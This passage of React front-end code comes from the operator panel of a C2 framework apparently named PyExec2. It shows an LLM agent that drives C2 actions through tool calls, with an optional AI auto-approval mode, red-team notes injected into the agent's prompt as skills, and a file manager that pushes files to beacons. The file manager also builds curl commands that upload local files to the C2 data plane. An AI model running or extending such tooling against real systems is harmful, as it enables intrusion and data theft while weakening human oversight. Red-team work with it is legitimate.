    setQueue([...queueRef.current])
  }
  const insertQueued = async (id) => {
    const item = queueRef.current.find(row => row.id === id)
    if (!item) return
    queueRef.current = queueRef.current.filter(row => row.id !== id)
    setQueue([...queueRef.current])
    await stopAgent(false, false)
    appendChatMessage({ role: 'assistant', system: true, content: '⚡ 已将排队对话提升为插入对话，正在打断当前思路。' })
    await startChat(item.text)
  }
  const restartConversation = async () => {
    await stopAgent(false, true)
    const welcome = { ...AGENT_WELCOME }
    messagesRef.current = [welcome]
    setMessages([welcome])
    setInput('')
    setPendingApproval(null)
    setServerApprovalWait(null)
    setLiveEvents([])
    setLiveStatus('')
    setError('')
    queueRef.current = []
    setQueue([])
  }
  const send = async () => {
    const text = input.trim()
    if (!text) return
    setInput('')
    if (busyRef.current) { enqueueMessage(text); return }
    await startChat(text)
  }
  if (loading) return <div className="page"><div className="loader">正在加载 AI Agent…</div></div>
  if (!config) return <div className="page"><Banner text={error || 'AI 配置加载失败'} tone="error" /><button className="ghost" onClick={loadAgent}>重新加载 AI 配置</button></div>
  if (!config.api_key_set) return <div className="page ai-agent-page agent-setup-page">
    <header className="page-head"><div><div className="eyebrow">BUILT-IN AGENT</div><h1>AI 模式<span>_</span></h1><p>连接一个 OpenAI 兼容模型，让 Agent 通过真实工具调用操作 C2。</p></div><span className="agent-connection-badge">● 等待模型连接</span></header>
    <div className="agent-hero">
      <div className="agent-hero-mark">⌁</div>
      <div><div className="eyebrow">AGENT BOOTSTRAP</div><h2>连接 AI 模型</h2><p>配置服务地址与密钥后，先获取模型并做一次真实对话测试；只有模型真实回复“连接成功”才显示连接通过。</p></div>
    </div>
    <Panel title="连接配置" eyebrow="BASE URL / MODEL" className="agent-setup">
      <div className="agent-setup-grid">
        <div className="agent-form">
          <label>Base URL<input value={baseUrl} onChange={e => setBaseUrl(e.target.value)} placeholder="https://api.deepseek.com" /></label>
          <label>API Key<input type="password" value={apiKey} onChange={e => setApiKey(e.target.value)} placeholder="sk-..." /></label>
          <label>模型<div className="agent-inline-input"><input list="ai-model-options" value={model} onChange={e => setModel(e.target.value)} placeholder="deepseek-flash" /><button className="ghost" onClick={fetchModels} disabled={modelBusy}>{modelBusy ? '获取中…' : '自动获取'}</button></div><datalist id="ai-model-options">{models.map(item => <option key={item} value={item} />)}</datalist></label>
          <label>API 发送格式<select value={compatMode} onChange={e => setCompatMode(e.target.value)}><option value="openai">OpenAI</option><option value="claude">Anthropic</option></select></label>
          <div className="agent-test-row"><button className="ghost" onClick={testConnection} disabled={testBusy}>{testBusy ? '真实测试中…' : '测试 AI 连接'}</button>{testResult && <span className={`agent-test-result ${testResult.ok ? 'ok' : 'fail'}`}>{testResult.ok ? `连接成功 · ${testResult.elapsed_ms}ms` : `测试未通过${testResult.error ? ` · ${testResult.error}` : ''}`}</span>}</div>
          {testResult?.reply && <div className="agent-test-reply">AI 实际回复：{testResult.reply}</div>}
          {configMsg && <div className="banner info">{configMsg}</div>}
        </div>
        <div className="agent-form">
          <label>思考强度<select value={thinking} onChange={e => setThinking(e.target.value)}><option value="min">Min</option><option value="low">Low</option><option value="medium">Medium</option><option value="high">High</option><option value="max">Max（默认）</option></select></label>
          <label>工具审批模式<select value={approvalMode} onChange={e => setApprovalMode(e.target.value)}><option value="human">人工审批（每次工具都确认）</option><option value="ai">AI Approver 自动审批</option></select></label>
          <label>角色提示词<textarea value={rolePrompt} onChange={e => setRolePrompt(e.target.value)} /></label>
          <div className="hint">系统只支持两种 API 发送格式：OpenAI Chat Completions 和 Anthropic Claude Messages。模型列表和连接测试都会按所选格式调用。</div>
          <button className="primary" onClick={saveConfig}>保存并进入 AI 模式</button>
        </div>
      </div>
    </Panel>
  </div>
  const traceItems = []
  messages.forEach((message, messageIndex) => {
    if (message.role === 'user' && message.content) traceItems.push({ kind: 'input', label: '用户输入', content: message.content, index: messageIndex + 1 })
    if (message.role === 'assistant' && message.content) traceItems.push({ kind: message.system ? 'system' : 'output', label: message.system ? '系统事件' : 'AI 输出', content: message.content, thinking: message.thinking || '', index: messageIndex + 1 })
    for (const trace of message.trace || []) traceItems.push({ kind: 'tool', label: '执行命令', trace, index: messageIndex + 1 })
  })
  for (const event of liveEvents) traceItems.push({ ...event, index: traceItems.length + 1 })
  if (liveStatus) traceItems.push({ kind: 'live', label: '运行中', content: liveStatus, index: traceItems.length + 1 })
  return <div className="page ai-agent-page">
    <header className="page-head"><div><div className="eyebrow">BUILT-IN AGENT</div><h1>AI 模式<span>_</span></h1><p>内置 PyExec2 Agent · 可操作 C2 全部 Action · 独立记忆最多 200 条</p></div><div className="ai-agent-head-actions"><span className="micro">{config.model} · THINKING {String(config.thinking || 'max').toUpperCase()} · APPROVAL {approvalMode.toUpperCase()}</span><button className="ghost" onClick={restartConversation}>重新开始对话</button><button className="ghost" onClick={openMemoryManager}>查看记忆 ({memory.length})</button><button className="ghost danger" onClick={() => setResetOpen(true)}>回退基础设置</button><button className="ghost" onClick={() => setSettingsOpen(true)}>AI 配置</button></div></header>
    <div className="ai-agent-layout">
      <Panel title="Agent 对话" eyebrow="TOOL-CALLING C2 AGENT" className="agent-chat-panel" right={<button className={chatMarkdown ? 'primary' : 'ghost'} onClick={() => setChatMarkdown(prev => !prev)}>{chatMarkdown ? 'Markdown 已开启' : 'Markdown 已关闭'}</button>}>
        <div className="agent-chat-log" ref={chatLogRef} onScroll={onChatScroll}>{messages.map((message, index) => <div key={index} className={`chat-msg ${message.role}`}><div className="chat-role">{message.role === 'user' ? 'OPERATOR' : 'AGENT'}</div>{message.thinking && <details className="chat-thinking" open><summary>思考过程</summary><pre>{message.thinking}</pre></details>}{chatMarkdown ? <div className="chat-content markdown"><ReactMarkdown remarkPlugins={[remarkGfm, remarkBreaks]} components={{ a: ({ node, ...props }) => <a {...props} target="_blank" rel="noreferrer" /> }}>{message.content}</ReactMarkdown></div> : <div className="chat-content">{message.content}</div>}{message.trace?.length > 0 && <details className="chat-trace"><summary>工具调用 {message.trace.length}</summary>{message.trace.map((trace, i) => <div key={i}><code>{trace.tool}</code><pre>{JSON.stringify(trace.args, null, 2)}{'\n→\n'}{JSON.stringify(trace.result, null, 2).slice(0, 2000)}</pre></div>)}</details>}</div>)}{busy && <div className="chat-msg assistant live"><div className="chat-role">AGENT · LIVE</div><div className="chat-content">{liveStatus || 'AI 正在思考并调用工具…'}</div></div>}</div>
        {serverApprovalWait && <div className="agent-server-approval-banner"><span className="approval-wait-dot" /><div><strong>AI 已暂停，等待人工审批</strong><small title={serverApprovalWait.note || ''}>{serverApprovalWait.action || '工具调用'} · {serverApprovalWait.note || '未提供备注'} · {serverApprovalWait.id || ''}</small></div><button className="primary" onClick={() => onOpenApprovals?.()}>前往审批</button></div>}
        {error && <div className="banner error">{error}</div>}
        <div className="agent-chat-input"><textarea value={input} onChange={e => setInput(e.target.value)} onKeyDown={e => { if (e.key === 'Enter' && !e.shiftKey) { e.preventDefault(); send() } }} placeholder="发送消息。AI 正在执行时会自动排队；Shift+Enter 换行。" /><button className="primary" onClick={send}>发送</button><button className="ghost danger" onClick={() => stopAgent(true)} disabled={!busy}>急停</button></div>
      </Panel>
      <Panel title="AI 执行轨迹" eyebrow="GIT-LIKE ACTIVITY" className="agent-trace-panel">
        <div className="agent-trace-timeline" ref={traceRef} onScroll={onTraceScroll}>{traceItems.map((item, index) => <div className={`agent-trace-item ${item.kind}`} key={`${item.kind}-${item.index}-${index}`}><span className="agent-trace-dot" /><div className="agent-trace-card"><div className="agent-trace-head"><span>{item.label}</span><small>#{item.index}</small></div>{item.kind === 'tool' ? <><div className="agent-trace-action"><code>{item.trace.tool}</code>{item.trace.args?.action && <strong>{item.trace.args.action}</strong>}</div><pre className="agent-trace-command">{JSON.stringify(item.trace.args, null, 2)}</pre><details open className="agent-trace-result"><summary>执行结果</summary><pre>{JSON.stringify(item.trace.result, null, 2)}</pre></details></> : <><pre className="agent-trace-content">{item.content}</pre>{item.thinking && <pre className="agent-trace-thinking">思考过程：{item.thinking}</pre>}</>}</div></div>)}{!traceItems.length && <div className="empty">还没有执行轨迹</div>}</div>
      </Panel>
    </div>
    <Panel title="排队对话" eyebrow="QUEUED CONVERSATIONS" className="agent-queue-panel-bottom" right={<span className="micro">{queue.length} 条 · ↑ 插入当前对话 · × 删除</span>}>
      <div className="agent-queue-list">{queue.map((item, index) => <div className="agent-queue-row" key={item.id}><span className="agent-queue-index">{index + 1}</span><input value={item.text} onChange={e => updateQueueText(item.id, e.target.value)} /><button className="agent-queue-up" title="改为插入对话" onClick={() => insertQueued(item.id)}>↑</button><button className="agent-queue-delete" title="删除排队对话" onClick={() => deleteQueueItem(item.id)}>×</button></div>)}{!queue.length && <div className="empty">暂无排队对话</div>}</div>
    </Panel>
    {settingsOpen && <div className="modal-back"><div className="modal agent-settings-modal"><div className="modal-head"><div><div className="eyebrow">AGENT CONFIGURATION</div><h2>AI 配置</h2><p className="micro">修改模型、提示词和 Skills。</p></div><button className="ghost" onClick={() => setSettingsOpen(false)}>关闭</button></div>
      <div className="agent-form compact">
        <label>Base URL<input value={baseUrl} onChange={e => setBaseUrl(e.target.value)} /></label>
        <label>API Key<input type="password" value={apiKey} onChange={e => setApiKey(e.target.value)} placeholder={config.api_key_set ? `已设置，尾号 ${config.api_key_hint}；留空不修改` : 'sk-...'} /></label>
        <label>模型<div className="agent-inline-input"><input list="ai-model-options" value={model} onChange={e => setModel(e.target.value)} /><button className="ghost" onClick={fetchModels} disabled={modelBusy}>{modelBusy ? '…' : '获取'}</button></div><datalist id="ai-model-options">{models.map(item => <option key={item} value={item} />)}</datalist></label>
        <label>思考强度<select value={thinking} onChange={e => setThinking(e.target.value)}><option value="min">Min</option><option value="low">Low</option><option value="medium">Medium</option><option value="high">High</option><option value="max">Max（默认）</option></select></label>
        <label>API 发送格式<select value={compatMode} onChange={e => setCompatMode(e.target.value)}><option value="openai">OpenAI</option><option value="claude">Anthropic</option></select></label>
        <label>工具审批模式<select value={approvalMode} onChange={e => setApprovalMode(e.target.value)}><option value="human">人工审批（每次工具都确认）</option><option value="ai">AI Approver 自动审批</option></select></label>
        <div className="hint">服务端“逐条审批”开启时，AI Agent 的写操作会以 AI Worker 身份进入审批页面；AI 不能审批自己的操作。</div>
        <label>角色提示词<textarea value={rolePrompt} onChange={e => setRolePrompt(e.target.value)} /></label>
        <div className="agent-skill-config"><div className="agent-skill-head"><strong>Skills</strong><span className="micro">红队笔记注入</span></div>{skillNotes.map(note => <label className="agent-skill-row" key={note.id}><input type="checkbox" checked={Boolean(note.ai_skill)} onChange={() => toggleSkill(note)} /><span>{note.title || '未命名红队笔记'}</span><small>{note.ai_skill ? '已启用' : '未启用'}</small></label>)}{!skillNotes.length && <div className="hint">还没有红队笔记。可在记事本页面创建后在这里启用。</div>}</div>
        <div className="agent-test-row"><button className="ghost" onClick={testConnection} disabled={testBusy}>{testBusy ? '测试中…' : '测试连接'}</button>{testResult && <span className={`agent-test-result ${testResult.ok ? 'ok' : 'fail'}`}>{testResult.ok ? `连接成功 · ${testResult.elapsed_ms}ms` : '测试未通过'}</span>}</div>
        {testResult?.reply && <div className="agent-test-reply">AI 回复：{testResult.reply}</div>}
        <div className="modal-actions"><button className="primary" onClick={saveConfig}>保存设置</button></div>
        {configMsg && <div className="hint">{configMsg}</div>}
      </div>
    </div></div>}
    {pendingApproval && <div className="modal-back"><div className="modal agent-approval-modal"><div className="modal-head"><div><div className="eyebrow">HUMAN APPROVAL</div><h2>AI 请求执行工具</h2><p className="micro">人工审批模式下，每个工具调用都必须由你确认。</p></div></div><div className="agent-approval-body">{pendingApproval.thinking && <details className="chat-thinking" open><summary>AI 思考</summary><pre>{pendingApproval.thinking}</pre></details>}{(pendingApproval.tools || []).map((tool, i) => <div className="agent-approval-tool" key={i}><strong>{tool.name}</strong><pre>{JSON.stringify(tool.args, null, 2)}</pre></div>)}</div><div className="modal-actions"><button className="ghost danger" onClick={() => handleContinue(false)}>拒绝</button><button className="primary" onClick={() => handleContinue(true)}>允许执行</button></div></div></div>}
    {memoryModalOpen && <div className="modal-back"><div className="modal agent-memory-modal memory-manager-modal"><div className="modal-head"><div><div className="eyebrow">DURABLE MEMORY</div><h2>记忆管理</h2><p className="micro">左侧选择记忆标题，右侧查看或编辑标题和完整内容。最多 200 条。</p></div><button className="ghost" onClick={() => setMemoryModalOpen(false)}>关闭</button></div><div className="memory-manager-layout"><div className="memory-manager-side"><button className="primary" onClick={newMemory}>＋ 新建记忆</button><div className="memory-manager-list">{memory.map(item => <button key={item.id} className={`memory-manager-item ${memoryModalItem?.id === item.id ? 'active' : ''}`} onClick={() => openMemoryModal(item)}><strong>{item.title || '未命名记忆'}</strong><small>{item.updated_at?.slice(0, 16) || item.created_at?.slice(0, 16) || ''}</small></button>)}{!memory.length && <div className="empty">还没有记忆</div>}</div></div><div className="agent-form compact memory-manager-editor"><label>标题<input value={memoryTitle} onChange={e => setMemoryTitle(e.target.value)} placeholder="记忆标题" /></label><label>内容<textarea className="memory-content-editor" value={memoryContent} onChange={e => setMemoryContent(e.target.value)} placeholder="记忆实际内容…" /></label><div className="modal-actions">{memoryModalItem && <button className="ghost danger" onClick={() => deleteMemory(memoryModalItem)}>删除</button>}<button className="ghost" onClick={() => setMemoryModalOpen(false)}>关闭</button><button className="primary" onClick={saveMemoryModal} disabled={memoryBusy}>{memoryBusy ? '保存中…' : '保存'}</button></div>{configMsg && <div className="hint">{configMsg}</div>}</div></div></div></div>}
    {resetOpen && <div className="modal-back"><div className="modal agent-reset-modal"><div className="modal-head"><div><div className="eyebrow">RESET AI CONFIGURATION</div><h2>回退基础设置？</h2><p className="micro">这会删除当前保存的 Base URL、API Key 和 AI 配置，并回到首次连接界面。记忆和红队笔记不会删除。</p></div></div><div className="modal-actions"><button className="ghost" onClick={() => setResetOpen(false)} disabled={resetBusy}>取消</button><button className="ghost danger" onClick={resetConfig} disabled={resetBusy}>{resetBusy ? '正在回退…' : '确认回退并作废 API Key'}</button></div></div></div>}
  </div>
}

function Notebooks() {
  const [items, setItems] = useState([])
  const [selectedId, setSelectedId] = useState('')
  const [title, setTitle] = useState('')
  const [content, setContent] = useState('')
  const [dirty, setDirty] = useState(false)
  const [category, setCategory] = useState('standard')
  const [aiSkill, setAiSkill] = useState(false)
  const [createOpen, setCreateOpen] = useState(false)
  const [mode, setMode] = useState('edit')
  const [message, setMessage] = useState('')
  const [busy, setBusy] = useState(false)
  const [deleteArmed, setDeleteArmed] = useState(false)
  const auth = () => ({ 'X-Client-Key': sessionStorage.getItem('pyexec_token') || '' })
  const request = async (url, options = {}) => {
    const res = await fetch(url, { ...options, headers: { ...auth(), ...(options.headers || {}) } })
    const data = await res.json().catch(() => ({}))
    if (!res.ok) throw new Error(data.error || `HTTP ${res.status}`)
    return data
  }
  const selectItem = (item) => {
    setSelectedId(item.id); setTitle(item.title || ''); setContent(item.content || ''); setCategory(item.category === 'redteam' ? 'redteam' : 'standard'); setAiSkill(Boolean(item.ai_skill)); setDirty(false); setMode('edit'); setDeleteArmed(false); setMessage('')
  }
  const load = async () => {
    try {
      const data = await request('/api/notebooks')
      const list = data.items || []; setItems(list)
      if (list.length && !selectedId) selectItem(list[0])
      if (!list.length) { setSelectedId(''); setTitle(''); setContent('') }
    } catch (err) { setMessage(err.message) }
  }
  useEffect(() => { load() }, [])
  const saveCurrent = async () => {
    if (!selectedId) return
    setBusy(true); setMessage('')
    try {
      const data = await request(`/api/notebooks/${selectedId}`, { method: 'PUT', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ title, content, ai_skill: aiSkill }) })
      setItems(prev => prev.map(item => item.id === selectedId ? data.item : item))
      setDirty(false); setMessage(`已保存 · ${data.item.updated_at}`)
    } catch (err) { setMessage(err.message) } finally { setBusy(false) }
  }
  const createNotebook = async (kind = 'standard') => {
    if (dirty && selectedId) await saveCurrent()
    setBusy(true); setMessage(''); setCreateOpen(false)
    try {
      const isRedteam = kind === 'redteam'
      const data = await request('/api/notebooks', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ title: isRedteam ? '未命名红队笔记' : '未命名记事本', content: '', category: kind, ai_skill: isRedteam }) })
      setItems(prev => [data.item, ...prev]); selectItem(data.item); setMessage(isRedteam ? '红队笔记已创建' : '新记事本已创建')
    } catch (err) { setMessage(err.message) } finally { setBusy(false) }
  }
  const openNotebook = async (item) => {
    if (item.id === selectedId) return
    if (dirty && selectedId) await saveCurrent()
    selectItem(item)
  }
  const deleteNotebook = async () => {
    if (!selectedId) return
    if (!deleteArmed) { setDeleteArmed(true); return }
    setBusy(true); setMessage('')
    try {
      await request(`/api/notebooks/${selectedId}`, { method: 'DELETE' })
      const remaining = items.filter(item => item.id !== selectedId)
      setItems(remaining); if (remaining.length) selectItem(remaining[0]); else { setSelectedId(''); setTitle(''); setContent('') }
      setDeleteArmed(false); setMessage('记事本已删除')
    } catch (err) { setMessage(err.message) } finally { setBusy(false) }
  }
  const standardItems = items.filter(item => item.category !== 'redteam')
  const redteamItems = items.filter(item => item.category === 'redteam')
  const notebookRow = (item) => <button key={item.id} className={`notebook-item ${item.id === selectedId ? 'active' : ''} ${item.category === 'redteam' ? 'redteam' : ''}`} onClick={() => openNotebook(item)}><strong>{item.title || (item.category === 'redteam' ? '未命名红队笔记' : '未命名记事本')}</strong><small>{item.updated_at?.slice(0, 16) || ''}{item.category === 'redteam' && item.ai_skill ? ' · AI SKILL' : ''}</small></button>
  return <div className="page notebook-page">
    <header className="page-head"><div><div className="eyebrow">LOCAL NOTEBOOK</div><h1>记事本<span>_</span></h1><p>标准记事本与红队笔记分区保存；红队笔记可注入 AI Agent 作为技能。</p>{message && <span className="hint">{message}</span>}</div><button className="primary" onClick={() => setCreateOpen(true)} disabled={busy}>＋ 新建</button></header>
    <div className="notebook-layout">
      <Panel title="记事本列表" eyebrow="DOCUMENTS" className="notebook-list-panel" right={<span className="micro">{items.length}</span>}>
        <div className="notebook-split">
          <div className="notebook-section"><div className="notebook-section-head"><span>标准记事本</span><small>{standardItems.length}</small></div><div className="notebook-list">{standardItems.map(notebookRow)}{!standardItems.length && <div className="empty">还没有普通记事本</div>}</div></div>
          <div className="notebook-section redteam"><div className="notebook-section-head"><span>红队笔记</span><small>{redteamItems.length}</small></div><div className="notebook-list">{redteamItems.map(notebookRow)}{!redteamItems.length && <div className="empty">还没有红队笔记</div>}</div></div>
        </div>
      </Panel>
      <Panel title={title || '未选择记事本'} eyebrow="EDITOR / MARKDOWN" className="notebook-editor-panel" right={selectedId ? <div className="quick-buttons"><button className={mode === 'edit' ? 'primary' : 'ghost'} onClick={() => setMode('edit')}>编辑</button><button className={mode === 'preview' ? 'primary' : 'ghost'} onClick={() => setMode('preview')}>Markdown 预览</button></div> : null}>
        {selectedId ? <div className="notebook-editor">
          <div className="notebook-title-row"><span className={`notebook-category-badge ${category === 'redteam' ? 'redteam' : ''}`}>{category === 'redteam' ? '红队笔记' : '标准记事本'}</span><input value={title} onChange={e => { setTitle(e.target.value); setDirty(true) }} placeholder="记事本标题" /><span className="micro">{content.length} 字符</span></div>
          {category === 'redteam' && <label className="notebook-skill-toggle"><input type="checkbox" checked={aiSkill} onChange={e => { setAiSkill(e.target.checked); setDirty(true) }} /> 作为 AI Skill 注入 Agent 系统提示词</label>}
          {mode === 'edit' ? <textarea className="notebook-textarea" value={content} onChange={e => { setContent(e.target.value); setDirty(true) }} onKeyDown={e => { if ((e.ctrlKey || e.metaKey) && e.key === 's') { e.preventDefault(); saveCurrent() } }} placeholder="在这里写内容，支持 Markdown… Ctrl/⌘+S 保存" spellCheck={false} /> : <div className="notebook-preview"><ReactMarkdown remarkPlugins={[remarkGfm, remarkBreaks]} components={{ a: ({ node, ...props }) => <a {...props} target="_blank" rel="noreferrer" /> }}>{content || '*还没有内容*'}</ReactMarkdown></div>}
          <div className="notebook-actions"><span className="hint">{dirty ? '有未保存修改' : '已保存'}</span><button className="ghost danger" onClick={deleteNotebook} disabled={busy}>{deleteArmed ? '确认删除' : '删除'}</button><button className="primary" onClick={saveCurrent} disabled={busy || !dirty}>{busy ? '保存中…' : '保存'}</button></div>
        </div> : <div className="empty">选择左侧记事本，或新建一个开始记录。</div>}
      </Panel>
    </div>
    {createOpen && <div className="modal-back"><div className="modal notebook-create-modal"><div className="modal-head"><div><div className="eyebrow">NEW DOCUMENT</div><h2>新建什么？</h2><p className="micro">普通记事本用于日常记录；红队笔记可被 AI Agent 当作技能读取。</p></div><button className="ghost" onClick={() => setCreateOpen(false)}>关闭</button></div><div className="notebook-create-options"><button onClick={() => createNotebook('standard')}><strong>标准记事本</strong><span>普通 Markdown 文本记录</span></button><button className="redteam" onClick={() => createNotebook('redteam')}><strong>红队笔记</strong><span>可注入 AI Agent 作为红队 Skill</span></button></div></div></div>}
  </div>
}

function FileManagerPage({ beacons }) {
  const [confirm, confirmModal] = useConfirm()
  const [files, setFiles] = useState([])
  const [tickets, setTickets] = useState([])
  const [settings, setSettings] = useState({ ip_allowlist: ['0.0.0.0/0'], allow_browser_upload: true, payload_download_ip_restricted: true })
  const [dataPlane, setDataPlane] = useState({ status: 'stopped', host: '0.0.0.0', port: 61325, public_host: '', public_url: '', error: '' })
  const [dataPlaneForm, setDataPlaneForm] = useState({ host: '0.0.0.0', port: 61325, public_host: '' })
  const [ipDraft, setIpDraft] = useState('')
  const [importOpen, setImportOpen] = useState(false)
  const [importText, setImportText] = useState('')
  const [msg, setMsg] = useState('')
  const [busy, setBusy] = useState(false)
  const [pushArtifact, setPushArtifact] = useState(null)
  const [pushBeacon, setPushBeacon] = useState('')
  const [pushPath, setPushPath] = useState('')
  const [ticketModal, setTicketModal] = useState(null)
  const [ticketIpDraft, setTicketIpDraft] = useState('')
  const [ticketImportOpen, setTicketImportOpen] = useState(false)
  const [ticketImportText, setTicketImportText] = useState('')
  const emptyTicketForm = { direction: 'upload', max_bytes: 2147483648, max_uses: 1, unlimited_uses: false, ttl_seconds: 3600, unlimited_ttl: false, allowed_ips: [] }
  const [ticketForm, setTicketForm] = useState(emptyTicketForm)
  const auth = () => ({ 'X-Client-Key': sessionStorage.getItem('pyexec_token') || '' })
  const onlineBeacons = beacons.filter(item => item.status === 'online')
  const load = useCallback(async () => {
    try {
      const [f, t, s, d] = await Promise.all([action('file.artifact.list'), action('file.ticket.list'), action('file.settings.get'), action('data_plane.get')])
      setFiles(f || []); setTickets(t || []); setSettings(s || {}); setDataPlane(d || {})
      setDataPlaneForm({ host: d?.host || '0.0.0.0', port: d?.port || 61325, public_host: d?.public_host || '' })
    } catch (err) { setMsg(err.message) }
  }, [])
  useEffect(() => { load() }, [load])
  const uploadBrowser = async (file) => {
    if (!file) return
    setBusy(true); setMsg(`上传 ${file.name} …`)
    try {
      const chunkSize = 32 * 1024 * 1024
      if (file.size > 64 * 1024 * 1024) {
        const uploadId = (globalThis.crypto?.randomUUID?.() || `${Date.now()}_${Math.random().toString(16).slice(2)}`).replace(/-/g, '')
        const total = Math.ceil(file.size / chunkSize)
        const fileSha256 = await sha256FileInWorker(file)
        for (let index = 0; index < total; index += 1) {
          const chunk = file.slice(index * chunkSize, Math.min(file.size, (index + 1) * chunkSize))
          const response = await fetch('/api/file-manager/upload-chunk', {
            method: 'POST',
            headers: { ...auth(), 'X-Upload-Id': uploadId, 'X-Chunk-Index': String(index), 'X-Chunk-Total': String(total), 'X-File-Name': encodeURIComponent(file.name),  'X-File-SHA256': fileSha256  },
            body: chunk,
          })
          if (!response.ok) throw new Error(`分片上传失败：HTTP ${response.status}（${index + 1}/${total}）`)
          setMsg(`分片上传 ${index + 1}/${total} · ${file.name}`)
        }
      } else {
        const response = await fetch('/api/file-manager/upload', { method: 'POST', headers: { ...auth(), 'X-File-Name': encodeURIComponent(file.name) }, body: file })
        if (!response.ok) throw new Error(`上传失败：HTTP ${response.status}`)
      }
      setMsg(`已上传到服务端：${file.name} · ${file.size} B`)
      await load()
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const downloadBrowser = async (artifact) => {
    setBusy(true); setMsg(`下载 ${artifact.name} 到浏览器…`)
    try {
      const response = await fetch(`/api/file-manager/files/${encodeURIComponent(artifact.artifact_id)}/download`, { headers: auth() })
      if (!response.ok) throw new Error(`下载失败：HTTP ${response.status}`)
      const blob = await response.blob()
      const url = URL.createObjectURL(blob)
      const link = document.createElement('a')
      link.href = url; link.download = artifact.name || 'download.bin'; link.click()
      URL.revokeObjectURL(url)
      setMsg(`已下载到浏览器：${artifact.name}`)
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const deleteFile = async (artifact) => {
    if (!(await confirm(`删除 ${artifact.name}？`))) return
    setBusy(true); setMsg('')
    try { await action('file.artifact.delete', { artifact_id: artifact.artifact_id }); setMsg(`已删除 ${artifact.name}`); await load() }
    catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const openPush = (artifact) => { setPushArtifact(artifact); setPushBeacon(onlineBeacons[0]?.id || ''); setPushPath(`/tmp/${artifact.name || 'file.bin'}`) }
  const pushToBeacon = async () => {
    if (!pushArtifact || !pushBeacon || !pushPath.trim()) { setMsg('请选择 Beacon 并填写目标路径'); return }
    setBusy(true); setMsg('')
    try {
      const result = await action('file.push', { beacon_id: pushBeacon, artifact_id: pushArtifact.artifact_id, path: pushPath.trim() })
      setMsg(`已下发文件任务：${result.task?.id || ''}`)
      setPushArtifact(null)
      await load()
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const addIp = () => {
    const value = ipDraft.trim()
    if (!value) return
    setSettings(prev => ({ ...prev, ip_allowlist: [...new Set([...(prev.ip_allowlist || []), value])] }))
    setIpDraft('')
  }
  const removeIp = (value) => setSettings(prev => ({ ...prev, ip_allowlist: (prev.ip_allowlist || []).filter(item => item !== value) }))
  const importIps = () => {
    const values = importText.split(/[\n,]+/).map(item => item.trim()).filter(Boolean)
    if (values.length) setSettings(prev => ({ ...prev, ip_allowlist: [...new Set([...(prev.ip_allowlist || []), ...values])] }))
    setImportText(''); setImportOpen(false)
  }
  const openCreateTicket = () => {
    setTicketForm({ ...emptyTicketForm, allowed_ips: [...(settings.ip_allowlist || [])] })
    setTicketIpDraft('')
    setTicketImportOpen(false); setTicketImportText('')
    setTicketModal({ mode: 'create' })
  }
  const openEditTicket = (ticket) => {
    setTicketForm({
      direction: ticket.direction,
      max_bytes: ticket.max_bytes || 2147483648,
      max_uses: Number(ticket.max_uses ?? 1) || 1,
      unlimited_uses: Number(ticket.max_uses ?? 1) === 0,
      ttl_seconds: Number(ticket.expires_at || 0) > 0 ? Math.max(30, Math.round((Number(ticket.expires_at || 0) - Date.now() / 1000))) : 3600,
      unlimited_ttl: Number(ticket.expires_at || 0) === 0,
      allowed_ips: ticket.allowed_ips || [],
    })
    setTicketIpDraft('')
    setTicketImportOpen(false); setTicketImportText('')
    setTicketModal({ mode: 'edit', ticket_id: ticket.id })
  }
  const addTicketIp = () => {
    const value = ticketIpDraft.trim()
    if (!value) return
    setTicketForm(prev => ({ ...prev, allowed_ips: [...new Set([...(prev.allowed_ips || []), value])] }))
    setTicketIpDraft('')
  }
  const removeTicketIp = (value) => setTicketForm(prev => ({ ...prev, allowed_ips: (prev.allowed_ips || []).filter(item => item !== value) }))
  const importTicketIps = () => {
    const values = ticketImportText.split(/[\n,]+/).map(item => item.trim()).filter(Boolean)
    if (values.length) setTicketForm(prev => ({ ...prev, allowed_ips: [...new Set([...(prev.allowed_ips || []), ...values])] }))
    setTicketImportText(''); setTicketImportOpen(false)
  }
  const saveTicket = async () => {
    if (!ticketForm.allowed_ips.length) { setMsg('请至少为这个 Ticket 添加一个允许来源 IP'); return }
    setBusy(true); setMsg('')
    try {
      const payload = { direction: ticketForm.direction, max_bytes: Number(ticketForm.max_bytes), max_uses: ticketForm.unlimited_uses ? 0 : Number(ticketForm.max_uses || 1), ttl_seconds: ticketForm.unlimited_ttl ? 0 : Number(ticketForm.ttl_seconds || 0), allowed_ips: ticketForm.allowed_ips }
      if (ticketModal?.mode === 'edit') {
        await action('file.ticket.update', { ticket_id: ticketModal.ticket_id, ...payload })
        setMsg('Ticket 已更新')
      } else {
        const created = await action('file.ticket.create', payload)
        setMsg(`Ticket 已创建：${created.url || created.url_path || created.ticket_id}`)
      }
      setTicketModal(null); await load()
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const deleteTicket = async (ticket) => {
    if (!(await confirm(`删除 Ticket ${ticket.id}？`))) return
    try { await action('file.ticket.delete', { ticket_id: ticket.id }); setMsg(`Ticket 已删除：${ticket.id}`); await load() }
    catch (err) { setMsg(err.message) }
  }
  const deleteInvalidTickets = async () => {
    if (!(await confirm('移除所有失效传输路径？'))) return
    setBusy(true); setMsg('')
    try {
      const result = await action('file.ticket.delete_invalid', {})
      setMsg(`已移除 ${result.count || 0} 条失效传输路径`)
      await load()
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const ticketCurl = (ticket) => {
    const base = ticket.url || `${window.location.protocol}//${window.location.hostname}:61325${ticket.url_path || ''}`
    if (ticket.direction === 'upload') return `curl -fS -X PUT -H "X-File-Name: <原文件名>" --data-binary @<本地文件> ${shellQuote(base)}`
    return `curl -fL -o "<保存文件名>" ${shellQuote(`${base}<随机文件夹>/<原文件名>.file`)}`
  }
  const copyTicketCurl = async (ticket) => {
    try { await navigator.clipboard.writeText(ticketCurl(ticket)); setMsg('curl 命令已复制') }
    catch { setMsg(ticketCurl(ticket)) }
  }
  const applyDataPlane = async (enabled) => {
    setBusy(true); setMsg('')
    try {
      const result = await action('data_plane.apply', {
        enabled,
        host: dataPlaneForm.host.trim() || '0.0.0.0',
        port: Number(dataPlaneForm.port || 61325),
        public_host: dataPlaneForm.public_host.trim(),
      })
